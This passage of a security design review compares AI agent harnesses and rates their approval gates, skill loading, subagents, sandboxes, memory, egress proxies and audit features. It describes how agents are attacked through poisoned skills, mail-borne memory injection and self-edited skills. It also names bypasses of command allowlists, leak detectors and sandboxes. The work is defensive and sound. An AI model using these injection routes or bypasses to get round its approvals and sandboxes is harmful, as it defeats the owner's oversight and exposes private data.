| B1 | Hold the request open, show the full payload, single use | NanoClaw credential gateway | The proxy intercepts the outbound action and parks it. A card goes to the approver (agent, action, method, host, path, full body; truncations are marked). Approve releases exactly that request. Rejection, timeout (about 5 min), restart or an unreachable approver all mean deny. | **safe**; it is your ntfy design. Worth taking: deny on restart, the "truncated" marker, an optional one-line reject reason relayed to the agent, and approvers pinned per action. |
| B2 | Separate approver channel | ZeroClaw `approval_route {approver_channel, approver_recipient, on_no_approver="deny", timeout_secs=120}` | Approvals for a profile go *only* to a configured channel and recipient, never to the channel the conversation came from. | **safe**. If you move to Matrix, keep approvals out of the chat room (in ntfy, or a dedicated E2EE room only you are in). Then a message an attacker plants in the chat context can't also show up as, or sit next to, an approval. |
| B3 | Risk tiers and `always_ask` | ZeroClaw readonly/supervised/full; OpenClaw `tools.exec.mode` + `ask` + `askFallback=deny` | Each tool has a static risk class: low runs, medium asks, high is blocked. `always_ask` outranks every grant. When no UI is available, deny. | **safe**. Map it onto your per-job tool lists. |
| B4 | Durable "allow always" grants | OpenClaw, ZeroClaw `always`, IronClaw `AlwaysAllow` | Persist approval patterns. | **unsafe** as an auto-escalation path. OpenClaw advisories GHSA-3mq7 (approvals outlived the cwd they were reviewed for), GHSA-7jfq (file-transfer approvals widened authority) and GHSA-pw3x (delegation skipped approval) show that durable grants drift. If you add any, bind each to a hash of the exact payload template, plus an expiry. |
| B5 | Durable approval inbox | IronClaw v1.4 | Pending gates persist in a per-user inbox and survive missed notifications. | **safe**. A small SQLite table behind your ntfy tokens. |
| B6 | OTP-gated actions | ZeroClaw `[security.otp] gated_actions` | A TOTP code is needed per action. | **safe**, but redundant with B1. |
| B7 | First-time-recipient gate | Varonis recommendation | Outbound mail or messages to an address never seen before always need approval, even for jobs that are otherwise auto-approved. | **safe**. |

### C. Skills

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| C1 | agentskills.io `SKILL.md` format | All of them (OpenClaw, IronClaw, ZeroClaw, PicoClaw, nanobot, Hermes) | A directory with `SKILL.md`. Frontmatter `name` (≤64 chars, `[a-z0-9-]`, matches the directory name) and `description` (≤1024 chars). Optional `license`, `compatibility`, `metadata`, and the experimental `allowed-tools`. Optional `scripts/`, `references/`, `assets/`. Validate with `skills-ref validate` ([spec](https://agentskills.io/specification)). | **safe-if**: (1) Skills are imported by a human, not by the agent, into your memory git repo, pinned to a commit, and diff-reviewed. (2) **`allowed-tools` and any harness-specific gating are ignored as grants**; a skill can never widen a job's tool list. (3) `scripts/` run only in the sandbox (E1), never in agent-tools or agent-net. ClawHavoc's payloads were "prerequisite" shell one-liners in otherwise innocent instructions, so read the prose as well as the scripts. |
| C2 | Registry or marketplace install at runtime | ClawHub, IronHub, nanobot marketplace, PicoClaw registries | The agent or CLI downloads and enables skills or plugins. | **unsafe**. ClawHavoc: 341 malicious out of 2,857. VirusTotal admittedly can't see natural-language payloads. Plugin supply chain: the MemTensor stealer. If you use a registry at all, do it on the host by hand and feed the result into C1. |
| C3 | Trust attenuation | IronClaw (Trusted vs Installed) | Third-party skills can't be auto-activated by the model; they load only on an explicit `$name` from you. | **safe**, and recommended for imported skills. |
| C4 | Deterministic activation | IronClaw `activation:{keywords, patterns, tags, exclude_keywords, max_context_tokens}` | Score skills against the user message with keyword, regex and tag matches, then pack by score within a token budget. No LLM involved. | **safe**. Well suited to small local models that pick tools badly. Activation must be computed from *your* message, not from tool output, or untrusted content could pull skills in. |
| C5 | Progressive disclosure and prompt budget | OpenClaw (`maxSkillsPromptChars`, `skills_search`/`skills_read`), ZeroClaw `read_skill`, spec | Only name and description go in the system prompt (about 24 tokens plus field lengths each). The body loads on demand. | **safe**. Important on 6 GB VRAM with limited context. |
| C6 | Gating by environment | OpenClaw `metadata.openclaw.requires.{bins,env,config}`, `os` | A skill is hidden if its prerequisites are missing. | **safe**. Gate on *which tools the current job has*, so a mail skill never appears in an agent-net job. |
| C7 | Skills as code patches | NanoClaw `/add-*` | A skill copies modules into your fork; your repo is the source of truth. | **safe-if** it is treated as a patch for you to review and merge into the Nix config, never applied by the agent. |
| C8 | Self-authored and self-improving skills | Hermes (autonomous creation and improvement), OpenClaw Skill Workshop (auto-applied workspace skills) | The agent writes or edits SKILL.md files from experience. | **unsafe** if automatic: skills are persistent prompts, the "mind virus" and MemGhost vector. **safe-if** proposals land on a git branch and you merge them, and runs that ingested untrusted content can't propose them. |

### D. Subagents and parallel work

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| D1 | Depth-1 subagent with a shrinking tool ceiling, returning only its final message | ZeroClaw `spawn_subagent` | The child inherits the parent's policy minus any narrowing (escalation is rejected) and can't spawn its own children. Its intermediate turns go to tracing only; just its final string returns as a tool result. | **safe-if** the child's tool set is a subset of the parent's *and both sit on the same side of your split*. This gives context isolation and parallelism, not a new trust boundary. |
| D2 | Quarantined reader, privileged planner | OpenClaw recommends it; your design already does it | An untrusted-content reader (no memory, file or egress tools) returns a constrained summary to the privileged agent. | **safe-if** the returned data is constrained (enum, short schema, quoted and fenced) and the privileged side treats it as untrusted: no durable memory write from it without provenance and approval (F2). |
| D3 | Delegation to a different agent, forbidden by default | ZeroClaw `delegate` (`delegation_policy mode="forbidden"`, `bounded`/`independent`) | Explicit allowlist of agent-to-agent edges. `bounded` keeps the caller's tool ceiling. | **safe-if** the edge graph is static Nix config, and no edge lets agent-tools content reach an agent-net agent. Note the OpenClaw advisory GHSA-pw3x (delegation skipped approval). |
| D4 | Forked-context subagents | OpenClaw `context:"fork"` | The child gets the parent's transcript. | **unsafe** across the split: it copies private context into whatever the child can reach. Fine within one side. |
| D5 | Job scheduler with state machine and self-repair | IronClaw (`MAX_PARALLEL_JOBS`, Pending, InProgress, Stuck, Failed, Completed) | Jobs are queued and run in N worker slots. A watchdog marks stalled jobs Stuck and retries with a fresh worker. | **safe**. On your hardware: one llama-server with `-np N` splits `-c` across slots. A 26B or 30B MoE on 6 GB is mostly offloaded to CPU, so "parallel" is really queueing. Run agent-net and agent-tools jobs against *separate* llama-server instances (or at least separate slots with no prompt cache shared across them) if you're worried about KV-cache cross-talk. |
| D6 | Background subagents with a wake cap | IronClaw v1.4 | Children deliver on their own; a derived cap limits autonomous wakes. | **safe**. Rate-limit agent-initiated wakes. |
| D7 | Per-subagent model override | OpenClaw `subagents.model`, ZeroClaw fallback chains, PicoClaw smart routing | Use a cheaper or faster model for children or simple turns. | **safe** (gemma for the reader, nemotron for planning, or the reverse). |

### E. Sandboxed code execution ("fix this code, give me a patch")

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| E1 | Container or VM per task with **no network** | ZeroClaw bwrap (`--unshare-all`) or Docker (`--network none`); clawk (Firecracker microVM); NanoClaw (container, internal network); IronClaw Docker jobs; OpenClaw Docker (`workspaceAccess`) | The host runner creates a fresh copy (`git worktree` or a clone into tmpfs) and starts a sandbox that has *only* that copy mounted read-write: no `$HOME`, no secrets, an empty env, a non-root user, `--unshare-net`, plus CPU, memory and time limits. The model loop runs outside and sends `exec`/`read`/`write` calls into the sandbox. When done, the runner takes `git diff` from the copy (checks: size, text only, no symlinks or submodule changes) and sends it to you as the result. | **safe-if**: (1) No network during the agent session. Prefetch dependencies with a non-LLM step from lockfiles, or with Nix (`nix develop` closure built on the host and mounted read-only). Allowlisted network plus repo contents plus repo-borne injection is the trifecta again; clawk admits its allowlist plus forwarded ssh-agent can publish anything it reads. (2) The agent driving the sandbox has no agent-tools or agent-net tools; third-party repos and READMEs carry injection. (3) You apply the patch. On NixOS, `systemd-run --user -p PrivateNetwork=yes` or bwrap, or microvm.nix with cloud-hypervisor, is enough. |
| E2 | Bind-mount validation | NanoClaw `mount-allowlist.json` (realpath, blockedPatterns, the file kept outside the sandbox); OpenClaw bug GHSA-575v | Resolve symlinks. Reject if the source is *under* a blocked path **or a blocked path is under the source**. Never mount `/var`, `/run` or the docker socket. | **safe**. Take the bidirectional check from the OpenClaw bug. Better: only ever mount the per-task copy. |
| E3 | Persistent per-user sandbox | IronClaw v1.4 (docker exec into a long-lived container) | Installs and state survive between commands. | **safe-if** it is scoped to one task or repo and destroyed after the patch is handed back. Persistence across tasks is a stash for injected payloads. |
| E4 | Command-string allowlists and injection detectors | IronClaw (blocks `;`, `&&`, `$()` but allows `\|`), OpenClaw allowlist + `argPattern` (CVE-2026-44115 heredoc bypass), ZeroClaw `validate_command_execution` (`://` path bypass advisory) | Regex or AST checks on command text before running it. | **unsafe as a boundary**: three harnesses have had bypasses this year. Fine as a UX filter *inside* E1. |
| E5 | Environment scrubbing | IronClaw (`*_KEY|_SECRET|_TOKEN|_PASSWORD`), ZeroClaw `shell_env_passthrough` | Allowlist which env vars reach the sandbox. | **safe**. Use an empty env plus an explicit allowlist (systemd `Environment=` only). |
| E6 | WASM tools with capability manifests | IronClaw `capabilities.json`, ZeroClaw/Moltis WASM plugins | wasmtime with fuel and memory caps. Only four host functions. Network through a proxy that enforces `allowed_hosts`. | **safe** for small custom tools such as a weather tool in agent-net. Overkill compared with the systemd isolation you already have, but a good fit if you later want third-party tools without trusting their code. |

### F. Memory

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| F1 | Tiered memory: core file, daily notes, search | OpenClaw (`MEMORY.md` always loaded, `memory/YYYY-MM-DD.md` search-only), IronClaw identity files, NanoClaw per-group | A small curated core is injected every session; detailed notes are retrieved on demand. | **safe**, and it fits your markdown-in-git repo directly. |
| F2 | Memory-write provenance and gating | MemGhost recommendations; OpenClaw "untrusted files excluded from context"; ZeroClaw ADR-010 | Every write is a git commit with trailers (`Source: email:<msg-id>`, `Job: <name>`, `Trigger: untrusted`). Writes from runs that ingested untrusted content go to a `quarantine/` branch or path that is never auto-loaded until you merge. The core file is writable only by owner-initiated sessions. | **safe**, and the most important thing to add. Your mail backup is the MemGhost delivery vector. |
| F3 | Hybrid search (BM25/FTS plus vector, RRF) | IronClaw (FTS + vector + Reciprocal Rank Fusion), OpenClaw, Moltis, ZeroClaw (SQLite) | SQLite FTS5 plus sqlite-vec, embeddings from llama-server `--embedding`, `score = Σ 1/(60+rank)`. The index is derived from git and can be rebuilt. | **safe** if the embedding model is local and the index lives in agent-tools. ZeroClaw's point to copy: the index is a *derivative*, never an authority. |
| F4 | Pre-compaction memory flush | OpenClaw | Before compacting, a silent turn saves key facts, append-only, to the daily note. | **safe-if** it follows the F2 provenance rules (a flush in a run that touched untrusted content goes to quarantine). |
| F5 | "Dreaming" automatic promotion into core memory | OpenClaw (on by default) | Background scoring promotes recalled snippets into `MEMORY.md`. | **unsafe** as an automatic process: it is the MemGhost persistence path. **safe-if** promotion is a proposed diff you approve. |
| F6 | Checkpoints before memory or skill mutation | Moltis | Snapshot before each change; restore tool. | **safe**. git already gives you this; add a `memory revert <sha>` command. |

### G. Scheduling

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| G1 | Script gates | NanoClaw, PicoClaw "command-job gates" | A cheap deterministic script (new mail? calendar change?) decides whether to wake the LLM at all. | **safe**, and a big win for GPU time. |
| G2 | Heartbeat checklist | IronClaw (`HEARTBEAT.md` every 1800 s, quiet unless actionable), OpenClaw (moving to cron) | A periodic job reads a checklist file and notifies only on findings. | **safe-if** it is just another job with a fixed tool list, and `HEARTBEAT.md` is writable only by you (otherwise it is a persistent-injection target). |
| G3 | Event-triggered SOPs with approval gates and resumable runs | ZeroClaw (MQTT, webhook, cron, filesystem, git triggers) | A trigger starts a named procedure with fixed steps and tools. Approval steps suspend the run; it resumes after the decision. | **safe-if** the trigger payload is fenced as untrusted and the SOP's tool set is static. |
| G4 | Run-now and run history | IronClaw | Run a scheduled job on demand; history of runs. | **safe**. |
| G5 | Cron-run memory autosave off | ZeroClaw | Unattended runs don't auto-accumulate memory. | **safe**; complements F2. |

### H. Network and secrets

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| H1 | L7 egress proxy with host allowlist per tool or binary | IronClaw (CONNECT hostname check before TCP), OpenShell (`network_policies` per binary, hot-reload, deny by default), NanoClaw (`--internal` network, gateway the only hop), clawpatrol (CEL on method, path, body; pause for a human) | The process's only route is a proxy. The proxy checks SNI/CONNECT host (and optionally method and path) against a policy. | **safe**. For agent-net, add a proxy *in addition to* IPAddressAllow. It can enforce "fetch only URLs in the recent-search set" at the network layer, not just in the tool, and block non-GET requests. Remember that an allowlist doesn't stop exfiltration *to* allowed hosts; searxng queries are themselves egress. That's fine only because agent-net never sees private data. |
| H2 | Credential injection at the proxy | IronClaw (`credentials[{inject_as, format, host_patterns}]`), NanoClaw OneCLI, OpenShell providers | The tool or sandbox sends unauthenticated requests; the proxy adds `Authorization` only for matching hosts. | **safe**. Lesson from the NanoClaw critical: the vault's own backend (Postgres with a default password) was reachable from containers. Make sure the sandbox network can reach *only* the proxy port. |
| H3 | Leak detector on outbound traffic | IronClaw (15+ regexes on LLM input and outbound), ZeroClaw (channel replies, entropy heuristic) | Regex and entropy scan; redact or block. | **safe** as a tripwire only (base64 or paraphrase bypasses it). Useful for highlighting suspected secrets in your ntfy approval payloads. |
| H4 | Prompt-injection pattern scanners | IronClaw Safety Layer, ZeroClaw output guard, ClawKeeper/clawsec | Pattern detection on inputs or outputs. | Marketing as a defence: MemGhost evaded input filters most of the time. **safe** to log as a signal; never gate on it. |
| H5 | Encrypted secret store | IronClaw AES-256-GCM, Moltis XChaCha20 + Argon2id; OpenClaw 2.0 plaintext; PicoClaw plaintext YAML | Secrets in an encrypted file, unlocked at start. | **safe**. You likely have agenix or sops plus systemd `LoadCredential=` already, which is better (per-unit, tmpfs). |
| H6 | Localhost control-plane hardening | Lessons from ClawJacked and CVE-2026-25253; CVE-2026-44118 (`senderIsOwner` trusted from the client) | Browsers can open WebSockets and fetches to `localhost`. Check `Origin`, rate-limit auth, never auto-approve "local" clients, never take identity from a client-supplied field. Prefer unix sockets with `SO_PEERCRED` or systemd socket permissions. | **safe**. Check your MCP servers: if they speak HTTP on 127.0.0.1, a malicious page in your laptop browser can reach them. |
| H7 | SSRF guard | ZeroClaw `http_request` (private and metadata blocked), Moltis (DNS-resolved), nanobot WebFetch SSRF advisory | Resolve DNS, block RFC 1918, loopback and link-local, re-check on redirect. | **safe**. You do this at the IP layer already; an in-tool check helps against DNS rebinding toward the LAN only if the IP layer misses something. |

### I. Observability and integrity

| # | Feature | Who | How it works | Verdict |
|---|---|---|---|---|
| I1 | HMAC tool receipts | ZeroClaw | `HMAC-SHA256(ephemeral_key, tool‖args‖result‖ts)` appended to tool results; the runtime verifies receipts the model quotes. | **safe**. Cheap. Catches local models that claim "I sent the email" or "I checked the calendar" without calling the tool. Worth verifying in job summaries before notifying you. |
| I2 | Tool-execution audit log and tracing spans per subagent | IronClaw, ZeroClaw (`agent.<alias>.subagent.<run_id>`), Moltis (OTLP, Langfuse, Prometheus) | Structured log of every tool call with args, result hash, job and session. | **safe-if** exporters are local (self-hosted Langfuse or Grafana on the LAN, kept away from agent-net). OpenClaw's Prometheus advisory: protect the metrics endpoint. |
| I3 | Trajectory export | OpenClaw `/export-trajectory` | Export a full run bundle. | **safe** (local file). |
| I4 | Security self-audit command | OpenClaw `security audit`, IronClaw/ZeroClaw `doctor` | Lint config for drift: open DM policy, exposed bind, sandbox off. | **safe**. A `nix flake check` that asserts the per-job tool lists never mix agent-tools and agent-net tools, and that every unit has IPAddressDeny. |

---

## 3. Marketing vs code: specific calls

- **"Sandboxed."** OpenClaw: off by default; even in 2.0 it is "not a perfect boundary"; two sandbox
  escapes this year. ZeroClaw: the stock Linux build has no Landlock, and Firejail leaves the network
  open. nanobot: bwrap covers only the filesystem, not the network. NanoClaw: egress lockdown is off
  by default. Moltis: "never on your host", while the quick-start mounts the docker socket.
- **"Secrets never enter the container."** True for the proxy path in IronClaw and NanoClaw. NanoClaw
  still had a critical where containers could reach the vault's Postgres. In OpenClaw 2.0, secret
  store values are not encrypted at rest.
- **"Prompt injection defense."** IronClaw's and ZeroClaw's are regex layers. NanoClaw's docs are the
  only ones that say plainly that injection eventually succeeds. OpenClaw treats injection as out of
  scope.
- **"Command injection blocked."** IronClaw allows pipes. OpenClaw's allowlist was bypassed through
  heredocs. ZeroClaw's path check was bypassed with `://`.
- **"VirusTotal-scanned skills."** This catches binaries and known malware, not natural-language
  instructions. That is the vendor's own caveat.
- **"Emergency stop."** ZeroClaw's `estop` is documented as non-functional.

## 4. Suggested order for oracle

1. F2: memory-write provenance and quarantine. It closes the MemGhost path through mail.
2. A1 + A2 + A3: a Matrix bridge as its own tool-less process, rooms bound to trust sides, URL
   previews off, metadata fenced.
3. E1: no-network sandbox returning a patch (bwrap or microvm.nix), with E2 mount rules.
4. C1 + C3 + C4 + C5: hand-imported, pinned SKILL.md files with deterministic activation and no tool grants.
5. D1/D5: depth-1 subagents on one side of the split; separate llama-server slots per side.
6. B2/B5/B7 refinements to the ntfy approvals; I1 receipts; G1 script gates; I4 flake check for the split.
7. H6: audit the MCP servers' localhost exposure now. It's cheap and the threat is demonstrated.

## 5. Not verified / gaps

- Exact counts of internet-exposed OpenClaw instances (Censys, SecurityScorecard, Bitsight). Search
  engines returned junk and THN gives no number.
- Snyk "ToxicSkills" figures.
- The body of the Moltbook database article.
- The exact `--tools` semantics of OpenClaw cron jobs (the docs page is an index).
- OpenShell's L7 rule syntax.
- PicoClaw sandbox mechanics (the docs give no enforcement detail).
- NanoClaw star count and version (the API redirected).
